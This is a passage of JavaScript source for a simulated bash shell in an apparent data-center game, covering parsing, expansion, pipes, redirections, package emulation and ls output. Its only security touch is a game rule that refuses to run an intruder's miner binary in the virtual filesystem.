/**
 * Bash dos servidores Linux.
 *
 * Interpreta a linha como o bash: aspas, variáveis ($VAR, ${VAR}, $?, $$),
 * substituição de comando ($(...) e `...`), curingas (*, ?, [..]) sobre o
 * sistema de arquivos virtual, pipes, ; && ||, redirecionamentos (> >> 2> 2>&1
 * &> <), aliases e laços "for x in ...; do ...; done".
 *
 * Os comandos de arquivo e texto (ls, cd, cat, grep, find, sed, awk, sort...)
 * rodam aqui sobre o T.linuxfs. Os comandos de sistema (virsh, journalctl,
 * storcli, ip...) continuam no shell de linux.js e recebem a saída por pipe.
 */
(function () {
  const T = DCT.term;
  const U = DCT.util;
  const EQ = DCT.data.equipment;
  const HW = DCT.data.hw;
  const LX = () => T.linux;
  const LF = () => T.linuxfs;
  const vms = () => DCT.sim.vms;
  const { pad, lpad, hash, z2, human } = T;
  const base = T.shells.linux;
  const run1 = base.exec;
  const baseComplete = base.complete;
  const txt = (l) => (typeof l === 'string' ? l : l && l.t != null ? String(l.t) : String(l));
  const W = 110;

  // ---------------- Pacotes ----------------
  /** Pacotes que o jogador pode instalar (apt/dnf install). pre: já vem instalado. */
  const PKG = {
    tree: { bins: ['tree'], v: { ubuntu: '2.1.1-2ubuntu3', debian: '2.1.0-1', rhel: '1.8.0-10.el9' }, kb: 47, repo: 'universe' },
    'net-tools': { bins: ['netstat', 'ifconfig', 'route', 'arp'], v: { ubuntu: '2.10-0.1ubuntu4', debian: '2.10-0.1', rhel: '2.0-0.64.20160912git.el9' }, kb: 204, repo: 'main' },
    sysstat: { bins: ['iostat', 'mpstat', 'sar', 'pidstat'], v: { ubuntu: '12.6.1-2', debian: '12.6.1-1', rhel: '12.5.4-7.el9' }, kb: 489, repo: 'main' },
    htop: { bins: ['htop'], v: { ubuntu: '3.3.0-4build1', debian: '3.2.2-2', rhel: '3.3.0-1.el9' }, kb: 171, pre: ['ubuntu'], repo: 'main' },
    ncdu: { bins: ['ncdu'], v: { ubuntu: '1.19-0.1', debian: '1.18-0.2', rhel: '1.19-1.el9' }, kb: 49, repo: 'universe' },
    jq: { bins: ['jq'], v: { ubuntu: '1.7.1-3build1', debian: '1.6-2.1', rhel: '1.6-16.el9' }, kb: 65, repo: 'main' },
    vim: { bins: ['vim'], v: { ubuntu: '2:9.1.0016-1ubuntu7.2', debian: '2:9.0.1378-2', rhel: '2:8.2.2637-20.el9_1' }, kb: 1700, pre: ['ubuntu'], repo: 'main', name: { rhel: 'vim-enhanced' } },
    'bind9-dnsutils': { bins: ['dig', 'nslookup', 'host'], v: { ubuntu: '1:9.18.28-0ubuntu0.24.04.1', debian: '1:9.18.28-1~deb12u2', rhel: '32:9.16.23-18.el9_4.6' }, kb: 159, pre: ['ubuntu'], repo: 'main', name: { rhel: 'bind-utils' } },
    wget: { bins: ['wget'], v: { ubuntu: '1.21.4-1ubuntu4.1', debian: '1.21.3-1+b2', rhel: '1.21.1-7.el9' }, kb: 334, pre: ['ubuntu', 'debian'], repo: 'main' },
    'lsb-release': { bins: ['lsb_release'], v: { ubuntu: '12.0-2', debian: '12.0-1', rhel: '' }, kb: 6, pre: ['ubuntu'], repo: 'main', only: ['ubuntu', 'debian'] },
    iotop: { bins: ['iotop'], v: { ubuntu: '0.6-42-ga14256a-0.2', debian: '0.6-42-ga14256a-0.1+b2', rhel: '0.6-30.el9' }, kb: 23, repo: 'universe' },
  };
  const pkgName = (k, id) => (PKG[k].name && PKG[k].name[id]) || k;
  const pkgByName = (n, id) => Object.keys(PKG).find((k) => pkgName(k, id) === n || k === n);
  const BIN_PKG = {};
  for (const [k, p] of Object.entries(PKG)) for (const b of p.bins) BIN_PKG[b] = k;
  function installed(dev, k) {
    const id = LF().distroId(dev);
    const p = PKG[k];
    if (p.only && !p.only.includes(id)) return false;
    return (p.pre || []).includes(id) || (dev.pkgs || []).includes(k);
  }
  /** Comandos que só existem em certas distribuições. */
  const ONLY = { apt: ['ubuntu', 'debian'], 'apt-get': ['ubuntu', 'debian'], 'apt-cache': ['ubuntu', 'debian'], dpkg: ['ubuntu', 'debian'], 'dpkg-query': ['ubuntu', 'debian'], dnf: ['rhel'], yum: ['rhel'], rpm: ['rhel'], 'subscription-manager': ['rhel'], 'firewall-cmd': ['rhel'], nmcli: ['rhel'], getenforce: ['rhel'], sestatus: ['rhel'], 'needs-restarting': ['rhel'], netplan: ['ubuntu'], resolvectl: ['ubuntu'], snap: ['ubuntu'], ufw: ['ubuntu'] };

  // ---------------- Estado do shell (por sessão ssh) ----------------
  function shState(env) {
    const ctx = env.ctx;
    if (!ctx.sh) {
      const dev = env.dev;
      const id = LF().distroId(dev);
      const host = T.hostName(dev);
      ctx.sh = {
        vars: {
          HOME: '/root', USER: 'root', LOGNAME: 'root', SHELL: '/bin/bash', HOSTNAME: host, TERM: 'xterm-256color', LANG: id === 'rhel' ? 'en_US.UTF-8' : 'C.UTF-8', SHLVL: '1', MAIL: '/var/mail/root',
          PATH: '/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin' + (id === 'ubuntu' ? ':/snap/bin' : id === 'rhel' ? ':/root/bin' : ''),
          SSH_CLIENT: T.NOC.ip + ' 51234 22', SSH_CONNECTION: T.NOC.ip + ' 51234 ' + (T.primaryIp(env.state, dev) || '10.0.1.2') + ' 22', SSH_TTY: '/dev/pts/0', XDG_SESSION_ID: String(hash('xs' + env.state.time.hour) % 900 + 3), XDG_RUNTIME_DIR: '/run/user/0', XDG_SESSION_TYPE: 'tty', HISTSIZE: id === 'rhel' ? '1000' : '', MOTD_SHOWN: id === 'ubuntu' ? 'pam' : '',
        },
        exported: new Set(['HOME', 'USER', 'LOGNAME', 'SHELL', 'HOSTNAME', 'TERM', 'LANG', 'SHLVL', 'MAIL', 'PATH', 'SSH_CLIENT', 'SSH_CONNECTION', 'SSH_TTY', 'XDG_SESSION_ID', 'XDG_RUNTIME_DIR', 'XDG_SESSION_TYPE']),
        aliases: id === 'rhel'
          ? { egrep: 'grep -E --color=auto', fgrep: 'grep -F --color=auto', grep: 'grep --color=auto', l: 'ls -d .* --color=auto', ll: 'ls -l --color=auto', ls: 'ls --color=auto', which: '(alias; declare -f) | /usr/bin/which --tty-only --read-alias --read-functions --show-tilde --show-dot', rm: 'rm -i', cp: 'cp -i', mv: 'mv -i', xzegrep: 'xzegrep --color=auto' }
          : id === 'debian' ? { ls: 'ls $LS_OPTIONS', ll: 'ls $LS_OPTIONS -l', l: 'ls $LS_OPTIONS -lA' }
            : { alert: 'notify-send --urgency=low', egrep: 'egrep --color=auto', fgrep: 'fgrep --color=auto', grep: 'grep --color=auto', l: 'ls -CF', la: 'ls -A', ll: 'ls -alF', ls: 'ls --color=auto' },
        last: 0,
      };
      for (const k of Object.keys(ctx.sh.vars)) if (ctx.sh.vars[k] === '') delete ctx.sh.vars[k];
      if (id === 'debian') ctx.sh.vars.LS_OPTIONS = '--color=auto';
      if (id === 'rhel') delete ctx.sh.aliases.which;
    }
    if (!ctx.cwd || ctx.cwd === '~') ctx.cwd = '/root';
    return ctx.sh;
  }

  // ---------------- Léxico ----------------
  const OPS = ['2>&1', '&>>', '2>>', '&&', '||', '>>', '&>', '2>', '>&2', '>', '<', '|', ';', '&'];
  function lex(line) {
    const toks = [];
    let i = 0;
    const n = line.length;
    while (i < n) {
      const ch = line[i];
      if (ch === ' ' || ch === '\t') { i++; continue; }
      if (ch === '#') break;
      const op = OPS.find((o) => line.startsWith(o, i));
      if (op) { toks.push({ op }); i += op.length; continue; }
      const segs = [];
      let cur = '';
      const flush = () => { if (cur) { segs.push({ s: cur, q: 0 }); cur = ''; } };
      while (i < n) {
        const c = line[i];
        if (c === ' ' || c === '\t' || c === '|' || c === ';' || c === '&' || c === '<') break;
        if (c === '>') break;
        if (c === '\\' && i + 1 < n) { flush(); segs.push({ s: line[i + 1], q: 1 }); i += 2; continue; }
        if (c === "'") {
          const j = line.indexOf("'", i + 1);
          if (j < 0) throw new Error('unexpected EOF while looking for matching `\'\'');
          flush(); segs.push({ s: line.slice(i + 1, j), q: 1 }); i = j + 1; continue;
        }
        if (c === '"') {
          flush();
          let j = i + 1, buf = '';
          const parts = [];
          while (j < n && line[j] !== '"') {
            if (line[j] === '\\' && j + 1 < n && '"\\$`'.includes(line[j + 1])) { buf += line[j + 1] === '$' ? '\u0001' : line[j + 1]; j += 2; continue; }
            if (line[j] === '$' && line[j + 1] === '(') { const k = matchParen(line, j + 1); if (buf) { parts.push({ s: buf, q: 2 }); buf = ''; } parts.push({ sub: line.slice(j + 2, k), q: 2 }); j = k + 1; continue; }
            if (line[j] === '`') { const k = line.indexOf('`', j + 1); if (k < 0) throw new Error('unexpected EOF while looking for matching ``\''); if (buf) { parts.push({ s: buf, q: 2 }); buf = ''; } parts.push({ sub: line.slice(j + 1, k), q: 2 }); j = k + 1; continue; }
            buf += line[j]; j++;
          }
          if (j >= n) throw new Error('unexpected EOF while looking for matching `"\'');
          if (buf || !parts.length) parts.push({ s: buf, q: 2 });
          segs.push(...parts); i = j + 1; continue;
        }
        if (c === '$' && line[i + 1] === '(') { flush(); const k = matchParen(line, i + 1); segs.push({ sub: line.slice(i + 2, k), q: 0 }); i = k + 1; continue; }
        if (c === '`') { flush(); const k = line.indexOf('`', i + 1); if (k < 0) throw new Error('unexpected EOF while looking for matching ``\''); segs.push({ sub: line.slice(i + 1, k), q: 0 }); i = k + 1; continue; }
        cur += c; i++;
      }
      flush();
      if (segs.length) toks.push({ w: segs });
    }
    return toks;
  }
  function matchParen(line, open) {
    let d = 0;
    for (let k = open; k < line.length; k++) {
      if (line[k] === '(') d++;
      else if (line[k] === ')') { d--; if (!d) return k; }
    }
    throw new Error("unexpected EOF while looking for matching `)'");
  }
  const rawWord = (w) => w.map((s) => (s.sub != null ? '$(' + s.sub + ')' : s.s)).join('');

  /** Lista de pipelines: [{ cmds: [{ words, redirs }], next }]. */
  function parse(toks) {
    const list = [];
    let pipe = [], cmd = { words: [], redirs: [] };
    const endCmd = () => { if (cmd.words.length || cmd.redirs.length) pipe.push(cmd); cmd = { words: [], redirs: [] }; };
    for (let i = 0; i < toks.length; i++) {
      const t = toks[i];
      if (t.w) { cmd.words.push(t.w); continue; }
      const op = t.op;
      if (op === '|') { if (!cmd.words.length) throw new Error("syntax error near unexpected token `|'"); endCmd(); continue; }
      if (op === ';' || op === '&&' || op === '||' || op === '&') {
        if (!cmd.words.length && !pipe.length) { if (op === '&') continue; throw new Error("syntax error near unexpected token `" + op + "'"); }
        endCmd(); list.push({ cmds: pipe, next: op }); pipe = []; continue;
      }
      if (op === '2>&1' || op === '>&2') { cmd.redirs.push({ op }); continue; }
      const nx = toks[i + 1];
      if (!nx || !nx.w) throw new Error("syntax error near unexpected token `newline'");
      cmd.redirs.push({ op, w: nx.w }); i++;
    }
    endCmd();
    if (pipe.length) list.push({ cmds: pipe, next: null });
    return list;
  }

  // ---------------- Expansão ----------------
  function varValue(sh, env, name) {
    if (name === '?') return String(sh.last);
    if (name === '$') return String(LF().sessionPid(env.state, env.dev));
    if (name === 'RANDOM') return String(hash('r' + env.session.n + Math.floor(Math.random() * 1e6)) % 32768);
    if (name === 'PWD') return env.ctx.cwd;
    if (name === 'OLDPWD') return sh.oldpwd || '';
    if (name === '#') return '0';
    if (name === '0') return '-bash';
    if (name === 'BASH_VERSION') return '5.2.21(1)-release';
    if (name === 'UID' || name === 'EUID') return '0';
    return sh.vars[name] != null ? sh.vars[name] : '';
  }
  function expandVars(s, sh, env) {
    return s.replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)(:-([^}]*))?\}|\$([A-Za-z_][A-Za-z0-9_]*|[?$#0])/g, (m, a, dflt, dv, b) => {
      const v = varValue(sh, env, a || b);
      return dflt && !v ? dv : v;
    }).replace(/\u0001/g, '$');
  }
  /** Expande uma palavra em zero ou mais argumentos. */
  function expandWord(w, sh, env, fs, run) {
    let out = '', globbable = false, split = false;
    for (const s of w) {
      if (s.sub != null) {
        const r = run(s.sub);
        let v = r.out.map(txt).join('\n').replace(/\n+$/, '');
        if (s.q === 0) { v = v.replace(/\s+/g, ' ').trim(); split = true; }
        out += v;
      } else if (s.q === 1) out += s.s.replace(/[*?[]/g, (c) => '\u0002' + c);
      else if (s.q === 2) out += expandVars(s.s, sh, env).replace(/[*?[]/g, (c) => '\u0002' + c);
      else {
        let v = s.s;
        if (v.startsWith('~') && out === '' && (v === '~' || v[1] === '/')) v = '/root' + v.slice(1);
        v = expandVars(v, sh, env);
        if (/[*?[]/.test(v)) globbable = true;
        if (/\$/.test(s.s)) split = true;
        out += v;
      }
    }
    if (globbable && fs) {
      const g = fs.glob(env.ctx.cwd, out.replace(/\u0002(.)/g, '$1'));
      if (g && g.length) return g;
    }
    const clean = out.replace(/\u0002/g, '');
    if (split && !w.some((s) => s.q)) return clean.split(/\s+/).filter(Boolean);
    return [clean];
  }

  // ---------------- Opções ----------------
  /** getopt simples: letras em withVal recebem valor; longs em longVal também. */
  function getopt(args, withVal, longVal) {
    withVal = withVal || '';
    longVal = longVal || [];
    const f = {}, pos = [];
    for (let i = 0; i < args.length; i++) {
      const a = args[i];
      if (a === '--') { pos.push(...args.slice(i + 1)); break; }
      if (a.startsWith('--') && a.length > 2) {
        const eq = a.indexOf('=');
        const k = eq > 0 ? a.slice(2, eq) : a.slice(2);
        if (eq > 0) f[k] = a.slice(eq + 1);
        else if (longVal.includes(k)) f[k] = args[++i];
        else f[k] = true;
        continue;
      }
      if (a.startsWith('-') && a.length > 1) {
        for (let j = 1; j < a.length; j++) {
          const ch = a[j];
          if (withVal.includes(ch)) { f[ch] = a.slice(j + 1) || args[++i]; break; }
          f[ch] = true;
        }
        continue;
      }
      pos.push(a);
    }
    return { f, pos };
  }

  // ---------------- Execução ----------------
  /** Executa a linha inteira. Retorna { out, code } (out = linhas para o terminal). */
  function runLine(env, line, depth, stdinTop) {
    depth = depth || 0;
    const sh = shState(env);
    const display = [];
    if (depth > 8) return { out: [{ t: '-bash: maximum nesting level exceeded', c: 'err' }], code: 1 };
    // laço for (forma de uma linha)
    const fm = line.match(/^\s*for\s+([A-Za-z_]\w*)\s+in\s+(.*?)\s*;\s*do\s+(.*?)\s*;?\s*done\s*(.*)$/);
    if (fm) {
      const fs = LF().fs(env);
      let items = [];
      try { for (const t of lex(fm[2])) if (t.w) items = items.concat(expandWord(t.w, sh, env, fs, (l) => runLine(env, l, depth + 1))); } catch (e) { return { out: [{ t: '-bash: ' + e.message, c: 'err' }], code: 2 }; }
      let code = 0;
      for (const it of items) {
        sh.vars[fm[1]] = it;
        const r = runLine(env, fm[3], depth + 1);
        display.push(...r.out); code = r.code;
        if (env.session.stack.indexOf(env.ctx) < 0) break;
      }
      if (fm[4] && fm[4].trim()) { const r = runLine(env, fm[4].replace(/^\s*[;&|]+\s*/, ''), depth + 1); display.push(...r.out); code = r.code; }
      sh.last = code;
      return { out: display, code };
    }
    let list;
    try { list = parse(lex(line)); } catch (e) { sh.last = 2; return { out: [{ t: '-bash: ' + e.message, c: 'err' }], code: 2 }; }
    let code = 0;
    for (let k = 0; k < list.length; k++) {
      const item = list[k];
      const prev = k > 0 ? list[k - 1].next : null;
      if (prev === '&&' && code !== 0) continue;
      if (prev === '||' && code === 0) continue;
      const r = runPipeline(env, item.cmds, depth, k === 0 ? stdinTop : null);
      display.push(...r.out);
      code = r.code;
      sh.last = code;
      if (item.next === '&') display.push('[1] ' + (LF().sessionPid(env.state, env.dev) + 40 + k));
      if (env.session.stack.indexOf(env.ctx) < 0 || env.ctx.pending) break;
    }
    return { out: display, code };
  }

  function runPipeline(env, cmds, depth, stdinTop) {
    const sh = shState(env);
    const shown = [];
    let stdin = stdinTop || null;
    let code = 0;
    let fs = null;
    const getFs = () => fs || (fs = LF().fs(env));
    for (let i = 0; i < cmds.length; i++) {
      const last = i === cmds.length - 1;
      const cm = cmds[i];
      // expansão dos argumentos
      let argv = [];
      const assigns = [];
      try {
        let firstWord = true;
        for (const w of cm.words) {
          const raw = rawWord(w);
          if (firstWord && /^[A-Za-z_]\w*=/.test(raw) && !w[0].q) {
            const eq = raw.indexOf('=');
            const val = expandWord([{ s: raw.slice(eq + 1), q: 2 }].concat(w.slice(1)), sh, env, null, (l) => runLine(env, l, depth + 1)).join(' ');
            assigns.push([raw.slice(0, eq), w.length > 1 ? expandWord(w, sh, env, null, (l) => runLine(env, l, depth + 1)).join(' ').slice(eq + 1) : val]);
            continue;
          }
          firstWord = false;
          argv = argv.concat(expandWord(w, sh, env, getFs(), (l) => runLine(env, l, depth + 1)));
        }
      } catch (e) { shown.push({ t: '-bash: ' + e.message, c: 'err' }); return { out: shown, code: 1 }; }
      if (!argv.length) {
        for (const [k, v] of assigns) sh.vars[k] = v;
        code = 0; stdin = []; continue;
      }
      // alias (só a primeira palavra, sem recursão infinita)
      const seen = new Set();
      while (sh.aliases[argv[0]] && !seen.has(argv[0])) {
        seen.add(argv[0]);
        const ex = [];
        for (const t of lex(sh.aliases[argv[0]])) if (t.w) ex.push(...expandWord(t.w, sh, env, getFs(), () => ({ out: [] })));
        argv = ex.concat(argv.slice(1));
      }
      // redirecionamentos
      let outTo = null, errTo = null, errToOut = false, mergeAll = false;
      for (const r of cm.redirs) {
        if (r.op === '2>&1') { errToOut = true; continue; }
        if (r.op === '>&2') continue;
        const target = expandWord(r.w, sh, env, null, (l) => runLine(env, l, depth + 1))[0];
        if (r.op === '<') {
          const n = getFs().stat(getFs().abs(env.ctx.cwd, target));
          if (!n) { shown.push({ t: '-bash: ' + target + ': No such file or directory', c: 'err' }); code = 1; stdin = []; argv = null; break; }
          if (n.t === 'd') { shown.push({ t: '-bash: ' + target + ': Is a directory', c: 'err' }); code = 1; argv = null; break; }
          stdin = getFs().read(n).map(txt);
        } else if (r.op === '2>' || r.op === '2>>') errTo = { path: target, append: r.op === '2>>' };
        else if (r.op === '&>' || r.op === '&>>') { outTo = { path: target, append: r.op === '&>>' }; mergeAll = true; }
        else outTo = { path: target, append: r.op === '>>' };
      }
      if (!argv) continue;
      const tty = last && !outTo;
      const res = runCmd(env, argv, stdin, { tty, depth, assigns, fs: getFs });
      let out = res.out;
      let errs = res.err;
      if (errToOut || mergeAll) { out = out.concat(errs); errs = []; }
      if (errTo) { if (errTo.path !== '/dev/null') writeTo(env, getFs(), errTo, errs, shown); }
      else shown.push(...errs.map((e) => (typeof e === 'string' ? { t: e, c: 'err' } : e)));
      shown.push(...res.notes);
      if (outTo) { writeTo(env, getFs(), outTo, out, shown); out = []; }
      code = res.code;
      fs = null; // o comando pode ter mudado arquivos ou estado
      if (last) shown.push(...out);
      else stdin = out.map(txt);
      if (env.session.stack.indexOf(env.ctx) < 0) break;
    }
    return { out: shown, code };
  }
  function writeTo(env, fs, to, lines, shown) {
    if (to.path === '/dev/null') return;
    const p = fs.abs(env.ctx.cwd, to.path);
    const r = fs.write(p, lines.map(txt), to.append);
    if (r.err) shown.push({ t: '-bash: ' + to.path + ': ' + ({ noent: 'No such file or directory', isdir: 'Is a directory', notdir: 'Not a directory', ro: 'Permission denied', protect: 'Operation not permitted' }[r.err] || 'Permission denied'), c: 'err' });
  }

  /** Roda um comando com stdin. Retorna { out, err, notes, code }. */
  function runCmd(env, argv, stdin, opts) {
    const sh = shState(env);
    const res = { out: [], err: [], notes: [], code: 0 };
    const c = {
      env, sh, argv, args: argv.slice(1), stdin, tty: opts.tty, depth: opts.depth,
      get fs() { return opts.fs(); },
      out: (t, cls) => res.out.push(cls ? { t: String(t), c: cls } : String(t)),
      seg: (segs) => res.out.push({ t: segs.map((s) => s[0]).join(''), s: segs }),
      err: (t) => { res.err.push(String(t)); if (!res.code) res.code = 1; },
      note: (t) => res.notes.push({ t: String(t), c: 'dim' }),
      lines: (arr) => { for (const l of arr) res.out.push(l); },
      set code(v) { res.code = v; }, get code() { return res.code; },
      abs: (p) => opts.fs().abs(env.ctx.cwd, p),
      run: (line, input) => runLine(env, line, (opts.depth || 0) + 1, input),
    };
    const cmd = argv[0];
    const dev = env.dev;
    const id = LF().distroId(dev);
    // pacote não instalado / comando de outra distribuição
    if (BIN_PKG[cmd] && !installed(dev, BIN_PKG[cmd])) { notFound(c, cmd, BIN_PKG[cmd]); return res; }
    if (ONLY[cmd] && !ONLY[cmd].includes(id)) {
      if ((cmd === 'apt' || cmd === 'apt-get') && id === 'rhel') { c.err('-bash: ' + cmd + ': command not found'); c.note('(RHEL usa dnf: dnf check-update · dnf upgrade · dnf install <pacote>)'); res.code = 127; return res; }
      if ((cmd === 'dnf' || cmd === 'yum') && id !== 'rhel') { notFound(c, cmd, null); c.note('(' + (id === 'debian' ? 'Debian' : 'Ubuntu') + ' usa apt: apt update · apt upgrade · apt install <pacote>)'); return res; }
      notFound(c, cmd, null); return res;
    }
    // executável por caminho (./script.sh, /usr/bin/ls)
    if (cmd.includes('/')) return execPath(c, res);
    const fn = CMD[cmd];
    if (fn) {
      try { fn(c); } catch (e) { c.err('-bash: ' + cmd + ': erro interno do simulador: ' + e.message); }
      return res;
    }
    if (RUN1.has(cmd)) return viaRun1(env, argv, stdin, res);
    notFound(c, cmd, null);
    return res;
  }
  function notFound(c, cmd, pkg) {
    const id = LF().distroId(c.env.dev);
    c.code = 127;
    if (id === 'ubuntu') {
      if (pkg) { c.err("Command '" + cmd + "' not found, but can be installed with:"); c.err(''); c.err('apt install ' + pkgName(pkg, id)); }
      else c.err(cmd + ': command not found');
    } else c.err('-bash: ' + cmd + ': command not found');
    c.code = 127;
  }
  /** Comandos do shell de linux.js (virsh, journalctl, storcli...). */
  function viaRun1(env, argv, stdin, res) {
    const e2 = Object.assign({}, env, {
      out: (t, cls) => { if (cls === 'dim') res.notes.push({ t: String(t), c: 'dim' }); else res.out.push(cls ? { t: String(t), c: cls } : String(t)); },
      err: (t) => { res.err.push(String(t)); res.code = 1; },
      ok: (t) => res.out.push({ t: String(t), c: 'ok' }),
      warn: (t) => res.out.push({ t: String(t), c: 'warn' }),
      dim: (t) => res.notes.push({ t: String(t), c: 'dim' }),
      hl: (t) => res.out.push({ t: String(t), c: 'hl' }),
      lines: (arr, cls) => { for (const l of arr) { if (cls === 'dim' || (l && l.c === 'dim')) res.notes.push(typeof l === 'string' ? { t: l, c: 'dim' } : l); else res.out.push(cls ? { t: l, c: cls } : l); } },
    });
    try { run1.call(base, e2, argv, argv.join(' '), [argv]); } catch (e) { res.err.push('erro interno do terminal: ' + e.message); res.code = 1; }
    // separa mensagens de erro reais (stderr) das linhas coloridas da saída
    if (!res.code && res.out.length && typeof res.out[0] === 'object' && res.out[0].c === 'err' && /^(error|usage|[\w./-]+: .*(not found|No such|cannot|invalid|unknown|failed|missing))/i.test(res.out[0].t)) {
      res.err.push(...res.out.map(txt)); res.out = []; res.code = 1;
    }
    void stdin;
    return res;
  }
  const RUN1 = new Set(['help', 'uptime', 'lscpu', 'nproc', 'free', 'df', 'lsblk', 'ip', 'ethtool', 'lspci', 'nvidia-smi', 'rocm-smi', 'amd-smi', 'ping', 'traceroute', 'mtr', 'ssh', 'sensors', 'ipmitool', 'dmesg', 'journalctl', 'smartctl', 'storcli', 'storcli64', 'perccli', 'perccli64', 'virsh', 'ceph', 'pcs', 'crm_mon', 'systemctl', 'top', 'reboot', 'shutdown', 'poweroff', 'halt', 'exit', 'logout', 'crontab', 'apt', 'apt-get', 'dnf', 'yum', 'ifconfig']);

  function execPath(c, res) {
    const fs = c.fs;
    const p = c.abs(c.argv[0]);
    const n = fs.stat(p);
    if (!n) { c.err('-bash: ' + c.argv[0] + ': No such file or directory'); c.code = 127; return res; }
    if (n.t === 'd') { c.err('-bash: ' + c.argv[0] + ': Is a directory'); c.code = 126; return res; }
    if (!/x/.test(n.mode || '')) { c.err('-bash: ' + c.argv[0] + ': Permission denied'); c.code = 126; return res; }
    if (n.bin) {
      const name = fs.basename(p);
      if (name === 'kdevtmpfsi') { c.note('(recusado pelo NOC: é o minerador do invasor — não rode isso)'); c.code = 126; return res; }
      if (CMD[name] || RUN1.has(name)) return runCmd(c.env, [name].concat(c.args), c.stdin, { tty: c.tty, depth: c.depth, fs: () => fs });
      c.err('-bash: ' + c.argv[0] + ': cannot execute binary file: Exec format error'); c.code = 126; return res;
    }
    return runScript(c, res, n);
  }
  function runScript(c, res, n) {
    const lines = c.fs.read(n).map(txt);
    let code = 0;
    for (const raw of lines) {
      const l = raw.trim();
      if (!l || l.startsWith('#')) continue;
      const r = runLine(c.env, l, (c.depth || 0) + 1);
      for (const o of r.out) { if (typeof o === 'object' && o.c === 'err') res.err.push(o.t); else if (typeof o === 'object' && o.c === 'dim') res.notes.push(o); else res.out.push(o); }
      code = r.code;
      if (c.env.session.stack.indexOf(c.env.ctx) < 0) break;
    }
    res.code = code;
    return res;
  }

  // ---------------- Formatação ----------------
  function modeStr(n) {
    const type = n.t === 'd' ? 'd' : n.t === 'l' ? 'l' : n.dev === 'b' ? 'b' : n.dev === 'c' ? 'c' : n.dev === 's' ? 's' : '-';
    const m = n.mode || (n.t === 'd' ? 'rwxr-xr-x' : n.t === 'l' ? 'rwxrwxrwx' : 'rw-r--r--');
    return type + m;
  }
  function mtimeParts(m) {
    if (Array.isArray(m)) return { Y: m[0], M: m[1], D: m[2], hh: m[3], mm: m[4], ss: 0 };
    return T.clock(m == null ? 0 : Math.max(0, m), hash('m' + m) % 3600);
  }
  function lsDate(m, nowH, full) {
    const p = mtimeParts(m);
    if (full) return p.Y + '-' + z2(p.M) + '-' + z2(p.D) + ' ' + z2(p.hh) + ':' + z2(p.mm) + ':' + z2(p.ss) + '.' + String(hash('ns' + m) % 1e9).padStart(9, '0') + ' -0300';
    const n = T.clock(nowH, 0);
    const days = (y, mo, d) => y * 372 + mo * 31 + d;
    const recent = Math.abs(days(n.Y, n.M, n.D) - days(p.Y, p.M, p.D)) < 183;
    return T.MON[p.M - 1] + ' ' + String(p.D).padStart(2, ' ') + ' ' + (recent ? z2(p.hh) + ':' + z2(p.mm) : ' ' + p.Y);
  }
  function lsClass(n) {
    if (n.t === 'l') return 'ln';
    if (n.t === 'd') return /w[tT]$/.test(n.mode || '') && /^rwxrwxrw/.test(n.mode || '') ? 'tmp' : 'dir';
    if (n.dev === 'b' || n.dev === 'c') return 'dev';
    if (n.dev === 's') return 'sock';
    if (/x/.test((n.mode || '').slice(0, 9))) return 'exe';
    if (/\.(gz|xz|zst|tar|tgz|zip|bz2|deb|rpm|7z)$/.test(n.name)) return 'arch';
    return null;
  }
  function humanSize(b) {
    if (b < 1024) return String(b);
    const u = ['K', 'M', 'G', 'T', 'P'];
    let v = b / 1024, i = 0;
    while (v >= 1024 && i < u.length - 1) { v /= 1024; i++; }
    return (v < 10 ? (Math.ceil(v * 10) / 10).toFixed(1) : String(Math.ceil(v))) + u[i];
  }
  /** Colunas como o ls (preenchimento por coluna). items: [{ name, cls }]. */
  function columns(items, width) {
    if (!items.length) return [];
    const n = items.length;
    for (let rows = 1; rows <= n; rows++) {
      const cols = Math.ceil(n / rows);
      const widths = [];
      for (let col = 0; col < cols; col++) {
        let w = 0;
        for (let r = 0; r < rows; r++) { const it = items[col * rows + r]; if (it) w = Math.max(w, it.name.length); }
        widths.push(w + 2);
      }
      if (widths.reduce((a, b) => a + b, 0) - 2 <= width || rows === n) {
        const lines = [];
        for (let r = 0; r < rows; r++) {
          const segs = [];
          for (let col = 0; col < cols; col++) {
            const it = items[col * rows + r];
            if (!it) continue;
            const next = items[(col + 1) * rows + r];
            segs.push([it.name, it.cls]);
            if (next) segs.push([' '.repeat(widths[col] - it.name.length), null]);
          }
          lines.push(segs);
        }
        return lines;
      }
    }
    return [];
  }

  // ---------------- Comandos ----------------
  const CMD = {};
  const fileErr = (c, cmd, p, why) => c.err(cmd + ": cannot access '" + p + "': " + (why || 'No such file or directory'));
  /** Lê os arquivos dos argumentos (ou stdin). Retorna [{ name, lines }] e reporta erros. */
  function inputs(c, files, cmd) {
    if (!files.length || (files.length === 1 && files[0] === '-')) return [{ name: '(standard input)', lines: c.stdin || [] }];
    const out = [];
    for (const f of files) {
      if (f === '-') { out.push({ name: '(standard input)', lines: c.stdin || [] }); continue; }
      const n = c.fs.stat(c.abs(f));
      if (!n) { c.err(cmd + ': ' + f + ': No such file or directory'); continue; }
      if (n.t === 'd') { c.err(cmd + ': ' + f + ': Is a directory'); continue; }
      out.push({ name: f, lines: c.fs.read(n).map(txt), node: n });
    }
    return out;
  }

  CMD.cd = (c) => {
    const sh = c.sh;
    let target = c.args.filter((a) => a !== '-L' && a !== '-P')[0];
    if (c.args.length > 1 && c.args.filter((a) => !a.startsWith('-')).length > 1) return c.err('-bash: cd: too many arguments');
    if (!target || target === '~') target = '/root';
    if (target === '-') { if (!sh.oldpwd) return c.err('-bash: cd: OLDPWD not set'); target = sh.oldpwd; c.out(target); }
    const p = c.abs(target);
    const n = c.fs.stat(p);
    if (!n) return c.err('-bash: cd: ' + target + ': No such file or directory');
    if (n.t !== 'd') return c.err('-bash: cd: ' + target + ': Not a directory');
    sh.oldpwd = c.env.ctx.cwd;
    c.env.ctx.cwd = p;
  };
  CMD.pwd = (c) => c.out(c.env.ctx.cwd);
  CMD.ls = (c) => {
    const { f, pos } = getopt(c.args, 'wIT', ['color', 'sort', 'time-style', 'width', 'ignore']);
    const fs = c.fs;
    const long = f.l || f.n || f.g || f.o;
    const all = f.a || f.all, almost = f.A || f['almost-all'];
    const human = f.h || f['human-readable'];
    const colorOn = c.tty && f.color !== 'never' && (f.color || f.color === '' || c.sh.vars.LS_OPTIONS || c.argv.includes('--color=auto') || c.argv.includes('--color=always') || f.color === 'always' || f.color === 'auto');
    const one = f['1'] || !c.tty;
    const targets = pos.length ? pos : ['.'];
    const files = [], dirs = [];
    let bad = false;
    for (const t of targets) {
